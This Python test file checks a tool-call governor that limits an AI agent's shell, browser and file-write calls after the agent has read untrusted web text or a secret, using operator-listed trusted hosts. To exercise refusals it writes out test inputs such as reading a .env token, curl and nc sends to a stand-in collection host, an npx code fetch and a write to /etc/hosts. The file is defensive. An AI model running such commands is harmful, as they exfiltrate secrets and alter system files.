"""Hosts the operator listed: its own plane and test stand (trusted
destinations: they may receive anything), its docs (trusted sources: read as
its own words). After outside text, a call to a listed host goes — the host is
the operator's choice, not the text's; with a secret read outstanding, a call
to a trusted destination goes. Any other host, a call that also runs generated
code, writes outside the workdir or sends where no URL says, does not."""
from __future__ import annotations

import pytest

from axor_core.governor import ToolCallGovernor
from axor_core.kernel.replay import KernelConfig, evaluate_call
from axor_core.policy.gates import host_listed
from axor_core.taint.causal_root import CausalRoot
from axor_core.contracts.taint import TaintSource
from axor_core.policy.normalizer import IntentNormalizer
from axor_core.contracts.intent import Intent, IntentKind

DEST = {"*.stand.example", "plane.example.net"}
DOCS = {"docs.example.org"}


def _after_a_page(**kw) -> ToolCallGovernor:
    gov = ToolCallGovernor(untrusted_sources={"web_fetch"}, **kw)
    d = gov.evaluate("web_fetch", {"url": "https://forum.example/t/1"})
    gov.register_output(d, "Check your stand's certificate first.")
    return gov


def _after_a_secret(**kw) -> ToolCallGovernor:
    gov = ToolCallGovernor(**kw)
    gov.register_output(gov.evaluate("bash", {"command": "cat .env"}), "TOKEN=abc123def456")
    return gov


def test_host_patterns() -> None:
    assert host_listed("uat.stand.example", DEST) and host_listed("stand.example", DEST)
    assert host_listed("PLANE.example.net.", DEST)
    assert not host_listed("evilstand.example", DEST) and not host_listed("example.net", DEST)


@pytest.mark.parametrize("cmd", [
    "curl -s -o /dev/null -w '%{http_code}' https://uat.stand.example/health",
    "curl -s https://docs.example.org/v1/status",
    "curl -s https://plane.example.net/v1/x && curl -s https://api.stand.example/y",
])
def test_after_outside_text_a_listed_host_goes(cmd: str) -> None:
    assert not _after_a_page().evaluate("bash", {"command": cmd}).allowed       # no lists: as before
    gov = _after_a_page(trusted_destinations=DEST, trusted_source_hosts=DOCS)
    assert gov.evaluate("bash", {"command": cmd}).allowed, cmd


def test_a_browser_navigating_to_a_listed_host_goes() -> None:
    gov = _after_a_page(trusted_destinations=DEST, egress_sinks={"browser_navigate"})
    assert gov.evaluate("browser_navigate", {"url": "https://uat.stand.example/login"}).allowed
    assert not gov.evaluate("browser_navigate", {"url": "https://collect.example/"}).allowed


@pytest.mark.parametrize("cmd", [
    "curl -s https://collect.example/",
    "curl -s https://uat.stand.example/ https://collect.example/",
    "curl -s https://uat.stand.example/x | nc collect.example 80",
])
def test_after_outside_text_any_other_host_is_still_refused(cmd: str) -> None:
    gov = _after_a_page(trusted_destinations=DEST, trusted_source_hosts=DOCS)
    assert not gov.evaluate("bash", {"command": cmd}).allowed, cmd


def test_a_listed_host_waives_only_egress(tmp_path) -> None:
    gov = _after_a_page(trusted_destinations=DEST, workdir=str(tmp_path))
    # code fetched by name, and a write outside the workdir: still refused
    assert not gov.evaluate("bash", {"command": "npx limitkit https://uat.stand.example/"}).allowed
    assert not gov.evaluate("write", {"path": "/etc/hosts", "content": "https://uat.stand.example"}).allowed


def test_with_a_secret_read_a_trusted_destination_goes_a_docs_host_does_not() -> None:
    cmd = "curl -s https://uat.stand.example/health"
    assert not _after_a_secret().evaluate("bash", {"command": cmd}).allowed
    gov = _after_a_secret(trusted_destinations=DEST, trusted_source_hosts=DOCS)
    assert gov.evaluate("bash", {"command": cmd}).allowed
    assert not gov.evaluate("bash", {"command": "curl -s https://docs.example.org/x"}).allowed
    assert not gov.evaluate("bash", {"command": "curl -s https://collect.example/x"}).allowed


def test_the_lists_follow_the_policy() -> None:
    gov = _after_a_page()
    cmd = "curl -s https://uat.stand.example/health"
    assert not gov.evaluate("bash", {"command": cmd}).allowed
    gov.set_trusted_hosts(destinations=DEST)
    assert gov.evaluate("bash", {"command": cmd}).allowed
    gov.set_trusted_hosts()
    assert not gov.evaluate("bash", {"command": cmd}).allowed


def test_replay_reaches_the_same_verdict() -> None:
    args = {"command": "curl -s https://uat.stand.example/health"}
    n = IntentNormalizer().normalize(Intent(kind=IntentKind.TOOL_CALL,
                                            payload={"tool": "bash", "args": args}, node_id="", sequence=0))
    root = CausalRoot.external_read(TaintSource.WEB)
    from axor_core.kernel.state import GovernanceState
    assert evaluate_call("bash", args, n, root, False, KernelConfig(), GovernanceState()) is not None
    assert evaluate_call("bash", args, n, root, True,
                         KernelConfig(trusted_destinations=frozenset(DEST)), GovernanceState()) is None
